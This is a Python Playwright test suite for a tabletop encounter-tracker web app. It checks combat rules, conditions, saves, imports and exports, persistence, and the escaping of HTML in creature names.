"""Browser test battery for the Encounters app.

Run from the repo root:  python tests/run_tests.py
Needs:  pip install playwright && playwright install chromium
(or set CHROME=/path/to/chrome to use an installed Chrome).

Tests run in parallel worker processes (see "runner" at the bottom; -j1 for one at a time).
Each test gets a fresh browser context (empty localStorage). A small hook (window.__e,
added by the test browser) evaluates code in the page, so tests can set up state
and inspect it; the app itself is not changed.
"""
import functools
import http.server, json, multiprocessing as mp, os, sys, tempfile, threading, time, traceback
from playwright.sync_api import sync_playwright

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PORT = int(os.environ.get("PORT", 8799))
URL = f"http://localhost:{PORT}/index.html"
TESTS = []


def test(fn):
    TESTS.append(fn)
    return fn


# Some tests need stat blocks and spells with mechanics the open data lacks (a ray roll table, lair uses, an upcast
# spell, aliases, habitat lists). They use a made-up book, tests/fixtures/test-book.json, so they run everywhere,
# GitHub included: a test marked @test_book starts with that file loaded as "Your files". A test marked @real_file
# checks your own file at local/my-books.json (the folder is git-ignored) and is skipped where there is none.
OWN_FILE = os.path.join(ROOT, "tests", "fixtures", "test-book.json")
REAL_FILE = os.path.join(ROOT, "local", "my-books.json")
USE_OWN_FILE = False


class Skip(Exception):
    pass


def test_book(fn):
    """The test starts with the made-up book (tests/fixtures/test-book.json) loaded as "Your files"."""
    @functools.wraps(fn)
    def run(b):
        global USE_OWN_FILE
        USE_OWN_FILE = True
        try:
            fn(b)
        finally:
            USE_OWN_FILE = False
    return run


def real_file(fn):
    """Only with your own file at local/my-books.json (git-ignored); skipped everywhere else."""
    @functools.wraps(fn)
    def run(b):
        if not os.path.exists(REAL_FILE):
            raise Skip("needs local/my-books.json")
        fn(b)
    return run


class AppDidNotLoad(Exception):
    """The page never booted (e.g. a JavaScript syntax error): every later test would fail the same way."""


class App:
    def __init__(self, browser, w=1366, h=900, query="", csp=False):
        # The page's security policy forbids eval, which window.__e (below) needs, so tests switch the policy off;
        # csp=True keeps it on (security_policy_holds): that test talks to the page with self.pg.evaluate() only.
        self.ctx = browser.new_context(viewport={"width": w, "height": h}, accept_downloads=True, bypass_csp=not csp)
        self.ctx.set_default_timeout(8000)  # a missing control fails in 8 s, not 30
        self.pg = self.ctx.new_page()
        self.errors = []
        self.pg.on("pageerror", lambda e: self.errors.append(str(e)))
        self.pg.on("console", lambda m: m.type == "error" and "404" not in m.text and self.errors.append(m.text))
        self.pg.on("response", lambda r: r.status >= 400 and "/img/" not in r.url and self.errors.append(f"{r.status} {r.url}"))
        self.pg.on("dialog", lambda d: d.accept(self.prompt_answer) if d.type == "prompt" else d.accept())
        self.prompt_answer = ""
        # window.__e runs code in the page's global scope, where the app's functions and state live
        self.ctx.add_init_script("window.__e = function (c) { return (0, eval)(c); };")
        if USE_OWN_FILE:  # put the file where "Add file" would store it, once, before the app starts
            f = json.load(open(OWN_FILE, encoding="utf-8"))
            f = {"name": "test-book.json", "monsters": f.get("monsters", []), "spells": f.get("spells", []), "aliases": f.get("aliases", {})}
            self.ctx.add_init_script("if(!localStorage.getItem('test-own-file')){localStorage.setItem('test-own-file','1');"
                                     "localStorage.setItem('encounter-tracker-monsters'," + json.dumps(json.dumps([f])) + ");}")
        self.pg.goto(URL + query)
        try:
            self.pg.wait_for_function("() => window.STARTED === true", timeout=15000)
        except Exception:
            raise AppDidNotLoad("the app did not start: " + ("; ".join(self.errors[:3]) or "no error reported"))
        # Data cards fold (27 Nov); tests look for controls inside them, so start with every card open.
        # folding_data_cards checks the real defaults.
        if not csp:
            self.pg.evaluate("() => { ui.dopen = {load:1,save:1,gen:1,rest:1,last:1,loot:1,links:1,svrec:1,log:1}; }")

    def e(self, code):
        return self.pg.evaluate("c => window.__e(c)", code)

    def j(self, code):
        return json.loads(self.e("JSON.stringify(" + code + ")"))

    def click(self, sel):
        self.pg.click(sel)
        self.pg.wait_for_timeout(30)  # handlers render synchronously; this only lets focus and scroll settle

    def select(self, *ids):
        self.e("ui.more=true;ui.sel={};" + "".join(f"ui.sel[{i}]=true;" for i in ids) + "renderBoard()")

    def pad(self, kind, amount, dtype=""):
        # kind: dmg, half, heal, temp or maxdn (damage that also lowers max HP); one Apply does it all
        if kind in ("heal", "temp"):
            dtype = kind
        self.e(f"ui.amt={amount};ui.dtype='{dtype}';ui.half={'true' if kind == 'half' else 'false'};"
               f"ui.mx={'true' if kind == 'maxdn' else 'false'};var f=curFx();if(f&&f.st){{if(ui.half)delete ui.pend[f.st];else ui.pend[f.st]=true;}}renderPad()")
        self.click('[data-act="papply"]')

    def mon(self, mid, qty=1):
        return self.e(f"addMon('{mid}',{qty});save();renderBoard();S.list.slice(-{qty}).map(function(c){{return c.id;}})")

    def pc(self, name="Hero", ac=15, hp=20, **extra):
        x = json.dumps(dict(id="lt" + name, name=name, ac=ac, hp=hp, ib=2, **extra))
        return self.e(f"S.lib.push({x});addPc(S.lib[S.lib.length-1]);save();renderBoard();S.list[S.list.length-1].id")

    def c(self, cid):
        return self.j(f"findC({cid})")

    def status(self, *names, search=False):
        self.click('[data-act="padstatus"]')
        for n in names:
            if search:
                self.pg.fill("#msearch", n.split()[0])
                self.pg.wait_for_timeout(150)
            self.click(f'[data-act="mi"][data-c="{n}"]')
        self.click('[data-act="mapply"]')
        self.click('[data-act="papply"]')

    def close(self):
        self.ctx.close()


def check(cond, msg):
    if not cond:
        raise AssertionError(msg)


def eq(a, b, msg=""):
    if a != b:
        raise AssertionError(f"{msg} expected {b!r}, got {a!r}")


# ---------------------------------------------------------------- tests
@test
def loads_without_errors(b):
    a = App(b)
    check(a.e("MON.length") > 100, "monster library should load")
    check(a.pg.title(), "page has a title")
    eq(a.errors, [], "console errors on load:")


@test
def stat_block_and_library_lookups(b):
    # monById() (cached index) must give exactly what MON.find gave: every id, strict match, first one wins
    a = App(b)
    eq(a.e("MON.every(function(m){return monById(m.id)===MON.find(function(x){return x.id===m.id})})"), True, "every stat block found by id")
    eq(a.e("monById('no-such-id')===undefined && monById(5)===undefined"), True, "unknown or non-string id finds nothing")
    eq(a.e("MON.push({id:'zz-test',name:'Z'});var r=monById('zz-test')&&monById('zz-test').name;MON.pop();r"), "Z", "index rebuilt when MON grows")
    eq(a.e("libOf({kind:'mon',libId:1})"), None, "libOf only for players")
    eq(a.errors, [], "console errors:")


@test
def add_monsters_through_ui(b):
    a = App(b)
    a.click('[data-act="openadd"]')
    a.pg.fill("#search", "goblin warrior")
    a.pg.wait_for_timeout(150)
    a.pg.fill('[data-act="qty"][data-m="mm-goblin-warrior"]', "3")
    a.pg.dispatch_event('[data-act="qty"][data-m="mm-goblin-warrior"]', "input")
    a.click('[data-act="addmon"][data-m="mm-goblin-warrior"]')
    L = a.j("S.list.map(function(c){return c.name})")
    eq(L, ["Goblin Warrior 1", "Goblin Warrior 2", "Goblin Warrior 3"], "names")
    check(all(a.j("S.list.map(function(c){return c.hp>0&&c.init!=null})")), "HP and initiative rolled")


@test
def add_party_through_ui(b):
    a = App(b)
    a.click('[data-act="openadd"]')
    a.click('[data-act="sub"][data-s="party"]')
    a.pg.check('[data-act="at"][data-l="l1"]')
    a.pg.check('[data-act="at"][data-l="l2"]')
    a.click('[data-act="addparty"]')
    eq(a.j("S.list.map(function(c){return c.kind})"), ["pc", "pc"], "two players added")
    check(a.pg.is_disabled('[data-act="addparty"]'), "add button disabled when nothing is ticked")
    eq(a.e("S.list.length"), 2, "no duplicates")


@test
def initiative_order_and_turns(b):
    a = App(b)
    g = a.mon("mm-goblin-warrior", 2)
    p = a.pc("Hero")
    a.e(f"findC({g[0]}).init=5;findC({g[1]}).init=18;renderBoard()")
    a.pg.fill(f'tr[data-id="{p}"] [data-act="init"]', "12")
    a.pg.press(f'tr[data-id="{p}"] [data-act="init"]', "Tab")
    eq(a.j("order().map(function(c){return c.id})"), [g[1], p, g[0]], "order by initiative")
    a.click('[data-act="next"]')
    eq(a.e("S.turnId"), g[1], "combat starts with highest")
    a.click('[data-act="next"]'); a.click('[data-act="next"]'); a.click('[data-act="next"]')
    eq((a.e("S.turnId"), a.e("S.round")), (g[1], 2), "wraps to round 2")
    a.e(f"findC({p}).hp=0;setDead(findC({p}));findC({g[0]}).hp=0;renderBoard()")
    a.click('[data-act="next"]')
    eq(a.e("S.turnId"), g[1], "dead creatures are skipped")


@test
def damage_temp_heal(b):
    a = App(b)
    m = a.mon("mm-goblin-warrior")[0]
    a.e(f"var c=findC({m});c.hp=c.max=20;c.temp=5")
    a.select(m)
    a.pad("dmg", 8)
    eq((a.c(m)["hp"], a.c(m)["temp"]), (17, 0), "temp HP absorbs first")
    a.select(m); a.pad("half", 7)
    eq(a.c(m)["hp"], 14, "half rounds down (7 -> 3)")
    a.select(m); a.pad("heal", 50)
    eq(a.c(m)["hp"], 20, "heal capped at max")
    a.select(m); a.pad("temp", 6)
    a.select(m); a.pad("temp", 3)
    eq(a.c(m)["temp"], 6, "temp HP does not stack, keeps higher")
    eq(a.j("ui.sel"), {}, "selection cleared after apply")


@test
def death_saves_and_dying(b):
    a = App(b)
    p = a.pc("Hero", hp=10)
    a.select(p); a.pad("dmg", 12)
    c = a.c(p)
    eq((c["hp"], c["ds"]), (0, {"s": 0, "f": 0}), "drops to 0 and starts death saves")
    a.select(p); a.pad("dmg", 3)
    eq(a.c(p)["ds"]["f"], 1, "damage at 0 HP adds a failure")
    a.e(f"S.turnId={p};renderBoard()")
    for _ in range(2):
        a.click('#turn [data-act="dsF"]')
    check("Dead" in a.c(p)["conds"], "three failures = dead")
    a.click('#turn [data-act="dsdec"][data-k="f"]') if a.pg.query_selector('#turn [data-act="dsdec"][data-k="f"]') else a.e(f"dsAct(findC({p}),'dsdec',{{dataset:{{k:'f'}}}});renderBoard()")
    check("Dead" not in a.c(p)["conds"], "removing a failure revives (undo)")
    a.e(f"S.turnId={p};renderBoard()")
    a.click('#turn [data-act="ds20"]')
    eq((a.c(p)["hp"], a.c(p)["ds"]), (1, None), "nat 20 = 1 HP")
    q = a.pc("Frail", hp=10)
    a.select(q); a.pad("dmg", 20)
    check("Dead" in a.c(q)["conds"], "massive damage (>= max beyond 0) kills outright")
    a.select(q); a.pad("heal", 5)
    check("Dead" not in a.c(q)["conds"] and a.c(q)["hp"] == 5, "healing a dead PC (e.g. Revivify) clears Dead")


@test
def typed_damage(b):
    a = App(b)
    sk, fe, gw = a.mon("mm-skeleton")[0], a.mon("mm-fire-elemental")[0], a.mon("mm-goblin-warrior")[0]
    p = a.pc("Raging", res=["fire"])
    a.e("S.list.forEach(function(c){c.hp=c.max=100})")
    a.select(sk, fe, gw, p); a.pad("dmg", 21, "fire")
    eq([a.c(x)["hp"] for x in (sk, fe, gw, p)], [79, 100, 79, 90], "fire: immune elemental, resistant PC (21->10)")
    a.select(sk, fe); a.pad("dmg", 9, "bludgeoning")
    eq([a.c(x)["hp"] for x in (sk, fe)], [61, 96], "bludgeoning: vulnerable x2, resistant half")
    a.e(f"findC({p}).conds.push('Raging')")
    a.select(p); a.pad("dmg", 10, "slashing")
    eq(a.c(p)["hp"], 85, "Raging halves slashing")
    check("damage" in a.pg.inner_text("#toast").lower(), "result note shown")
    eq(a.e("ui.dtype"), "", "type resets after apply")


@test
def statuses_and_incapacitated(b):
    a = App(b)
    m = a.mon("mm-goblin-warrior")[0]
    a.select(m); a.status("Paralyzed")
    eq(sorted(a.c(m)["conds"]), ["Incapacitated", "Paralyzed"], "Paralyzed adds Incapacitated")
    a.click(f'tr[data-id="{m}"] [data-act="cond"][data-c="Paralyzed"]')
    eq(a.c(m)["conds"], [], "removing Paralyzed removes auto Incapacitated")
    a.select(m); a.status("Half cover", search=True)
    a.select(m); a.status("3/4 cover", search=True)
    eq(a.c(m)["conds"], ["3/4 cover"], "cover levels are exclusive")
    eq(a.e(f"effAC(findC({m}))"), a.c(m)["ac"] + 5, "3/4 cover adds +5 AC")


@test
def condition_immunity(b):
    a = App(b)
    sk, gw = a.mon("mm-skeleton")[0], a.mon("mm-goblin-warrior")[0]
    p = a.pc("Elfy", cimm=["charmed"])
    a.select(sk, gw, p); a.status("Poisoned", "Charmed")
    eq(a.c(sk)["conds"], ["Charmed"], "skeleton immune to Poisoned")
    eq(a.c(p)["conds"], ["Poisoned"], "player immune to Charmed")
    eq(sorted(a.c(gw)["conds"]), ["Charmed", "Poisoned"], "goblin gets both")
    check("Immune" in a.pg.inner_text("#toast"), "skipped creatures listed")


@test
def saves_view(b):
    a = App(b)
    a.mon("mm-skeleton")
    a.pc("Hero", saves={"str": 1, "dex": 5, "con": 2, "int": 0, "wis": 1, "cha": 0}, saveProf=["dex"], adv=["dex"])
    a.click('[data-act="saves"]')
    check(a.e("ui.drawer && S.tab==='def'"), "Defences opens as a drawer")
    a.click('[data-act="dsv"][data-n="1"]')
    t = a.pg.inner_text("#drawer .defs")
    check("DEX +3" in t, "skeleton Dex save shown (ability mod)")
    check("DEX +5" in t and "ADV" in t.upper(), "player Dex save with species advantage")
    check("VULNERABLE" in t.upper() and "bludgeoning" in t, "skeleton defences on its line")
    eq(a.e("document.querySelectorAll('#drawer .drow').length"), 2, "one line per creature")
    check("DEX" not in a.pg.inner_text("#tbl"), "no save badges cluttering the rows")
    a.e("document.querySelector('#bar [data-act=saves]').click()"); check(a.e("!ui.drawer"), "tapping again closes")


@test
def groups(b):
    a = App(b)
    g = a.mon("mm-goblin-warrior", 2) + a.mon("mm-skeleton", 1)
    a.select(*g)
    a.prompt_answer = "Ambush"
    a.click('[data-act="padgroup"]')
    eq(len(set(a.j("S.list.map(function(c){return c.init})"))), 1, "group shares one initiative")
    eq(set(a.j("S.list.map(function(c){return c.cg})")), {"Ambush"}, "group name set")
    a.select(*g); a.click('[data-act="padgroup"]')
    eq(a.j("S.list.filter(function(c){return c.cg}).length"), 0, "ungroup")


@test
def remove_with_confirm(b):
    a = App(b)
    g = a.mon("mm-goblin-warrior", 3)
    a.e(f"S.turnId={g[0]}")
    a.select(g[0])
    a.click('[data-act="padremove"]')
    eq(a.e("S.list.length"), 3, "first tap only arms")
    a.click('[data-act="padremove"]')
    eq(a.e("S.list.length"), 2, "second tap removes")
    check(a.e("S.turnId") in g[1:], "turn moves to someone still in combat")


@test
def max_hp_down_and_reset(b):
    a = App(b)
    p = a.pc("Hero", hp=30)
    a.select(p); a.pad("maxdn", 8)
    eq((a.c(p)["max"], a.c(p)["hp"]), (22, 22), "max HP reduced (e.g. Spectre)")
    a.select(p); a.click('[data-act="padhp"][data-k="maxreset"]')
    eq(a.c(p)["max"], 30, "reset restores max")


@test
def edit_monster_and_extras(b):
    a = App(b)
    m = a.mon("mm-goblin-warrior", 2)
    a.e(f"S.edit={m[0]};S.tab='edit';ui.drawer=true;renderDrawer()")
    a.pg.fill('[data-ed="name"]', "Boss <b>x</b>"); a.pg.press('[data-ed="name"]', "Tab")
    a.pg.fill('[data-ed="ac"]', "17"); a.pg.press('[data-ed="ac"]', "Tab")
    a.pg.fill('[data-ed="max"]', "40"); a.pg.press('[data-ed="max"]', "Tab")
    a.click('[data-act="exadd"]')
    a.pg.fill('[data-ex="n"]', "Big Axe"); a.pg.press('[data-ex="n"]', "Tab")
    a.click('[data-act="excopy"]')
    c = a.c(m[0])
    eq((c["name"], c["ac"], c["max"]), ("Boss <b>x</b>", 17, 40), "edits saved")
    eq(a.c(m[1])["x"][0]["n"], "Big Axe", "extras copied to the other goblin")
    check(a.pg.query_selector("#tbl b:text('x')") is None and "<b>x</b>" in a.pg.inner_text("#tbl"), "names are escaped (no HTML injection)")


@test
def player_sheet_and_new_character(b):
    a = App(b)
    a.click('[data-act="openadd"]'); a.click('[data-act="sub"][data-s="party"]')
    a.pg.fill("#newchar", "Pip"); a.click('[data-act="newchar"]')
    l = a.j("S.lib.find(function(l){return l.name==='Pip'})")
    eq((l["ac"], l["hp"], l["chk"]), (10, 10, True), "name-only character defaults to 10/10")
    a.pg.fill("#newchar", "Pip, AC 14"); a.click('[data-act="newchar"]')
    eq(a.j("S.lib.filter(function(l){return l.name==='Pip'}).length"), 1, "same name updates, no duplicate")
    eq(a.e("S.lib.find(function(l){return l.name==='Pip'}).ac"), 14, "AC updated")
    p = a.e("addPc(S.lib.find(function(l){return l.name==='Pip'}));S.list[S.list.length-1].id")
    a.e(f"S.edit={p};S.tab='edit';ui.drawer=true;renderDrawer()")
    a.pg.fill('[data-pe="abil"][data-k="dex"]', "18"); a.pg.press('[data-pe="abil"][data-k="dex"]', "Tab")
    a.pg.check('[data-pe="prof"][data-k="dex"]')
    a.pg.fill('[data-pe="imm"]', "poison, nonsense"); a.pg.press('[data-pe="imm"]', "Tab")
    a.pg.fill('[data-ed="max"]', "26"); a.pg.press('[data-ed="max"]', "Tab")
    l = a.j("S.lib.find(function(l){return l.name==='Pip'})")
    eq((l["saves"]["dex"], l["imm"], l["hp"], l["ib"]), (6, ["poison"], 26, 4), "sheet saved to library")
    a.e(f"S.list=S.list.filter(function(c){{return c.id!=={p}}});addPc(S.lib.find(function(l){{return l.name==='Pip'}}))")
    eq(a.j("S.list[S.list.length-1].max"), 26, "re-added player keeps edited max HP")


@test
def kanka_import(b):
    a = App(b)
    n = len(json.load(open(os.path.join(ROOT, "players.json"), encoding="utf-8")))
    a.click('[data-act="openadd"]'); a.click('[data-act="sub"][data-s="party"]')
    a.click('[data-act="kanka"]')
    a.pg.wait_for_function("window.__e('S.lib.filter(function(l){return l.k}).length')>0")
    eq(a.e("S.lib.filter(function(l){return l.k}).length"), n, "all Kanka players imported")
    k = a.j("S.lib.find(function(l){return l.k&&l.hpEst})")
    eq(k["hp"], k["hpEst"], "new Kanka players get estimated HP")
    a.e(f"var l=S.lib.find(function(l){{return l.k===\"{k['k']}\"||l.k=={k['k']}}});l.hp=99;l.hpMan=true;renderDrawer()")
    a.click('[data-act="kanka"]')
    a.pg.wait_for_timeout(400)
    check(a.pg.query_selector('[data-act="usekhp"][data-l="all"]'), "Use Kanka HP for all offered when hand-set HP differs")
    a.click('[data-act="usekhp"][data-l="all"]')
    eq(a.e("S.lib.filter(khpDiff).length"), 0, "all aligned with Kanka")
    eq(a.e("S.lib.filter(function(l){return l.k}).length"), n, "second import adds no duplicates")


@test
def effects_hidden_from_players(b):
    a = App(b)
    a.click('[data-act="openadd"]'); a.click('[data-act="sub"][data-s="effects"]')
    a.pg.fill("#fxname", "Secret lair"); a.pg.dispatch_event("#fxname", "input")
    a.pg.fill("#fxinit", "20"); a.pg.dispatch_event("#fxinit", "input")
    a.pg.uncheck("#fxvis")
    a.click('[data-act="addfx"]')
    eq(a.j("S.list.map(function(c){return [c.kind,c.init,c.vis]})"), [["fx", 20, False]], "hidden effect added")
    a.click('#drawer .dh .tab.on')  # tapping the open tab closes the drawer
    a.click('[data-act="present"]')
    check("Secret lair" not in a.pg.inner_text("body"), "hidden effect not shown in table view")


@test
def prepared_encounters(b):
    a = App(b)
    a.pc("Hero")
    a.mon("mm-goblin-warrior", 2)
    a.e("ui.encName='Road ambush';ui.encNote='fog'")
    msg = a.e("encSave()")
    check("Saved" in msg, msg)
    a.e("S.list=S.list.filter(function(c){return c.kind==='pc'});renderBoard()")
    a.e("encLoad(S.enc[0],false);renderBoard()")
    eq(sorted(a.j("S.list.map(function(c){return c.kind})")), ["mon", "mon", "pc"], "load keeps players, brings monsters back")
    a.e("encLoad(S.enc[0],true);renderBoard()")
    eq(a.e("S.list.filter(function(c){return c.kind==='mon'}).length"), 4, "add brings reinforcements")
    eq(len(set(a.j("S.list.filter(function(c){return c.kind==='mon'}).map(function(c){return c.name})"))), 4, "reinforcements get unique names")


@test
def export_saves_a_file_when_sharing_fails(b):
    """Bug X1: on a Windows desktop browser Export said "Sharing failed. Try again." and no file was saved."""
    a = App(b)
    a.pc("Hero")
    stub = ("window.SHARED=0;navigator.canShare=function(){return true};"
            "navigator.share=function(){window.SHARED++;return Promise.reject(new DOMException('no','NotAllowedError'))};")
    a.e(stub + "S.tab='data';S.dsec='bak';ui.drawer=true;renderDrawer()")
    with a.pg.expect_download():  # mouse device: download, as on any desktop browser
        a.click('#drawer [data-act="export"]')
    eq(a.e("window.SHARED"), 0, "a desktop browser downloads instead of opening the share sheet")
    a.e("window.__mm=window.matchMedia;window.matchMedia=function(q){return {matches:/coarse/.test(q),addEventListener:function(){},addListener:function(){}}}")
    with a.pg.expect_download():  # touch device: share sheet first; if it fails, the file is still saved
        a.click('#drawer [data-act="export"]')
    a.pg.wait_for_timeout(100)
    eq(a.e("window.SHARED"), 1, "a touch device uses the share sheet")
    check("downloads" in a.pg.inner_text("#drawer"), "the message says where the file went")
    # bug X2: the combat log had the same problem and also said nothing
    a.e("S.logs=[{name:'Test',start:new Date().toISOString(),e:[]}];window.SHARED=0;S.dsec='sess';renderDrawer()")
    with a.pg.expect_download():  # still a touch device here: share fails, file is downloaded
        a.click('#drawer [data-act="logdl"]')
    a.pg.wait_for_timeout(100)
    eq(a.e("window.SHARED"), 1, "combat log: share sheet on touch"); check("downloads" in a.pg.inner_text("#toast"), "combat log: message says where it went")
    a.e("window.matchMedia=window.__mm")
    with a.pg.expect_download():
        a.click('#drawer [data-act="logdl"]')
    eq(a.e("window.SHARED"), 1, "combat log: desktop downloads without the share sheet")


@test
def export_import_roundtrip(b):
    a = App(b)
    a.pc("Hero"); a.mon("mm-skeleton", 2)
    a.e("S.hook='https://discord.com/api/webhooks/123456/abc-DEF_1';S.tab='data';S.dsec='bak';ui.drawer=true;renderDrawer()")
    with a.pg.expect_download() as dl:
        a.click('[data-act="export"]')
    path = os.path.join(tempfile.mkdtemp(), "x.json")
    dl.value.save_as(path)
    check("webhooks" not in open(path, encoding="utf-8").read(), "the Discord webhook link is not in the backup file")
    old = os.path.join(tempfile.mkdtemp(), "old.json")        # a backup from before this rule still carries one
    o = json.load(open(path, encoding="utf-8")); o["state"]["hook"] = "https://discord.com/api/webhooks/999/other"
    json.dump(o, open(old, "w", encoding="utf-8"))
    a.e("S.list=[];save();renderBoard()")
    a.pg.set_input_files("#impfile", old)
    a.pg.wait_for_timeout(400)
    eq(a.e("S.list.length"), 3, "import restores the encounter")
    eq(a.e("S.hook"), "https://discord.com/api/webhooks/123456/abc-DEF_1", "import keeps this device's webhook link, never the file's")
    bad = os.path.join(tempfile.mkdtemp(), "bad.json")
    open(bad, "w").write('{"nope":1}')
    a.pg.set_input_files("#impfile", bad)
    a.pg.wait_for_timeout(300)
    eq(a.e("S.list.length"), 3, "bad file changes nothing")


@test
def persists_after_reload(b):
    a = App(b)
    p = a.pc("Hero"); a.mon("mm-skeleton")
    a.select(p); a.pad("dmg", 4)
    a.pg.reload(); a.pg.wait_for_function("window.STARTED === true")
    eq((a.e("S.list.length"), a.c(p)["hp"]), (2, 16), "state survives reload")


@test
def corrupt_storage_recovers(b):
    a = App(b)
    a.pg.evaluate("localStorage.setItem('encounter-tracker-app-v1','{broken');localStorage.setItem('encounter-tracker-monsters','nope')")
    a.pg.reload(); a.pg.wait_for_function("window.STARTED === true")
    eq(a.errors, [], "no errors with corrupt storage:")
    eq(a.e("S.list.length"), 0, "starts empty")
    # valid JSON with the wrong shapes (an old or hand-edited save) is repaired instead of breaking the screen
    a.pg.evaluate("""localStorage.setItem('encounter-tracker-app-v1', JSON.stringify({list:[{id:'3',name:7,hp:'x',max:'9',kind:'pc'},{id:9,name:'no stat block',kind:'mon'},null],enc:5,lib:null,atTable:null,logs:'x',tab:'data',dsec:'nope'}))""")
    a.pg.reload(); a.pg.wait_for_function("window.STARTED === true")
    a.e("ui.drawer=true;renderAll()")
    eq(a.errors, [], "no errors with wrong-shaped storage:")
    eq(a.j("[S.list.length,S.list[0].id,S.list[0].name,S.list[0].max,S.enc,S.lib,S.next]"), [1, 3, "7", 9, [], [], 4], "state repaired")
    check(a.pg.is_visible('[data-act="dfold"][data-k="perm"]'), "an unknown Data section falls back to Session")


@test
def table_window_read_only(b):
    a = App(b)
    a.mon("mm-goblin-warrior", 2)
    t = App.__new__(App)
    t.ctx, t.errors = a.ctx, []
    t.pg = a.ctx.new_page()
    t.pg.on("pageerror", lambda e: t.errors.append(str(e)))
    t.pg.goto(URL + "?view=table"); t.pg.wait_for_function("window.STARTED === true")
    eq(t.e("S.list.length"), 2, "table window shows the same encounter")
    check(not t.pg.query_selector('[data-act="next"]'), "no DM controls in the table window")
    a.select(*a.j("S.list.map(function(c){return c.id})")); a.pad("dmg", 1)
    t.pg.wait_for_timeout(400)
    eq(t.j("S.list.map(function(c){return c.hp})"), a.j("S.list.map(function(c){return c.hp})"), "updates live")
    eq(t.errors, [], "table window errors:")


@test
def clear_all_needs_two_taps(b):
    a = App(b)
    a.mon("mm-goblin-warrior", 2)
    a.click('[data-act="clear"]')
    eq(a.e("S.list.length"), 2, "first tap arms")
    a.click('[data-act="clear"]')
    eq(a.e("S.list.length"), 0, "second tap clears")


@test
def custom_monster_file(b):
    a = App(b)
    f = os.path.join(tempfile.mkdtemp(), "homebrew.json")
    json.dump({"monsters": [{"id": "hb-ooze", "name": "Glitter Ooze", "ac": 9, "hp": 30, "abil": [12, 6, 16, 1, 6, 2],
                             "extra": [["Immune", "Acid; Blinded"]], "hab": ["swamp"], "aka": ["Shiny Slime"]}, {"name": "broken"}],
               "spells": [{"n": "Glitter Burst", "l": 1, "tx": "Each creature in a 10-foot sphere makes a Dexterity saving throw, taking 2d6 Radiant damage on a failed save."},
                          {"n": "no text"}],
               "aliases": {"Sparkle Pop": "Glitter Burst"}}, open(f, "w"))
    a.e("S.tab='data';S.dsec='src';ui.drawer=true;renderDrawer()")
    with a.pg.expect_navigation():
        a.pg.set_input_files("#monfile", f)
    a.pg.wait_for_function("window.STARTED === true")
    m = a.mon("hb-ooze")[0]
    a.select(m); a.pad("dmg", 10, "acid")
    eq(a.c(m)["hp"], a.c(m)["max"], "homebrew immunity works")
    # the same file can carry spells, other names for them, habitats and older names
    eq(a.j("[CUSTOM[0].monsters.length,CUSTOM[0].spells.length]"), [1, 1], "invalid entries are left out")
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    eq(a.j("[REF.spells.filter(function(x){return x.n==='Glitter Burst'&&x.src==='homebrew.json';}).length,REF.spells.filter(function(x){return x.n==='Sparkle Pop'&&x.a==='Glitter Burst';}).length]"), [1, 1], "spell and its other name are in the reference")
    eq(a.j("[genFits(MON.find(function(x){return x.id==='hb-ooze';}),'swamp'),genFits(MON.find(function(x){return x.id==='hb-ooze';}),'desert')]"), [True, False], "habitat from the file is used")
    a.e("ui.drawer=true;S.tab='add';S.sub='monsters';ui.q='shiny';renderDrawer()")
    check("Glitter Ooze" in a.pg.inner_text('#drawer') and "2014: Shiny Slime" in a.pg.inner_text('#drawer'), "an older name finds the stat block")
    a.e("ui.q='';S.tab='data';S.dsec='src';renderDrawer()")
    check("1 stat blocks, 1 spells" in a.pg.inner_text('#drawer'), "the file is listed with its contents")
    check(not a.errors, a.errors)


@test
def edge_cases(b):
    a = App(b)
    g = a.mon("mm-goblin-warrior", 2)
    a.select(g[0]); a.pad("dmg", 999)
    eq(a.c(g[0])["hp"], 0, "monster at 0")
    a.select(g[0]); a.pad("heal", 3)
    eq(a.c(g[0])["hp"], 3, "monster healed from 0")
    a.e("S.list.forEach(function(c){c.hp=0});S.turnId=null;renderBoard()")
    a.click('[data-act="next"]')
    eq(a.e("S.turnId"), None, "all dead: combat does not start, no crash")
    a.e("S.list.push({id:S.next++,kind:'fx',name:'Lair',desc:'',init:20,vis:true,ac:0,hp:0,max:0,temp:0,conds:[],cr:'',spent:{}});renderBoard()")
    a.click('[data-act="selall"]') if a.pg.query_selector('[data-act="selall"]') else None
    eq(a.e("S.list.filter(function(c){return c.kind==='fx'&&ui.sel[c.id]}).length"), 0, "effects never get selected")
    p = a.pc("Gone")
    a.e(f"S.lib=S.lib.filter(function(l){{return l.name!=='Gone'}});S.edit={p};S.tab='edit';ui.drawer=true;renderDrawer()")
    a.select(p); a.pad("dmg", 2, "fire")
    eq(a.c(p)["hp"], 18, "player removed from party library still takes damage")
    a.e(f"S.stat='pc';S.statC={p};S.tab='stat';renderDrawer();ui.sv=2;renderBoard()")
    q = a.e("S.lib.push({id:'old1',name:'Old save',ac:12,hp:9,ib:0});addPc(S.lib[S.lib.length-1]);renderBoard();S.list[S.list.length-1].id")
    a.e(f"S.stat='pc';S.statC={q};renderDrawer()")
    a.select(q); a.pad("dmg", 2, "cold")
    eq(a.c(q)["hp"], 7, "old-format player (no Kanka fields) works")
    m = a.mon("mm-goblin-warrior")[0]
    a.e(f"findC({m}).conds.push('Petrified');findC({m}).hp=findC({m}).max=40")
    a.select(m); a.pad("dmg", 10, "force")
    eq(a.c(m)["hp"], 35, "Petrified resists all damage")
    a.e("ui.amt=0;ui.sel={};ui.sel[" + str(m) + "]=true;renderPad()")
    check(a.e("document.querySelector('[data-act=papply]').disabled"), "nothing to apply: Apply disabled")
    eq(a.c(m)["hp"], 35, "amount 0 does nothing")
    eq(a.errors, [], "errors:")


@test
def remove_last_and_turn_state(b):
    a = App(b)
    m = a.mon("mm-goblin-warrior")[0]
    a.click('[data-act="next"]')
    a.select(m); a.click('[data-act="padremove"]'); a.click('[data-act="padremove"]')
    eq((a.e("S.list.length"), a.e("S.turnId")), (0, None), "removing the only creature ends combat state")
    a.click('[data-act="next"]')
    eq(a.errors, [], "errors:")


@test
def undo_last_change(b):
    a = App(b)
    m = a.mon("mm-goblin-warrior")[0]
    hp = a.c(m)["hp"]
    a.select(m); a.pad("dmg", 3)
    a.click('[data-act="undo"]')
    eq(a.c(m)["hp"], hp, "undo restores HP")
    check(not a.pg.query_selector('[data-act="undo"]'), "undo is one step and then hidden")
    a.click('[data-act="next"]'); a.click('[data-act="undo"]')
    eq(a.e("S.turnId"), None, "undo next turn")
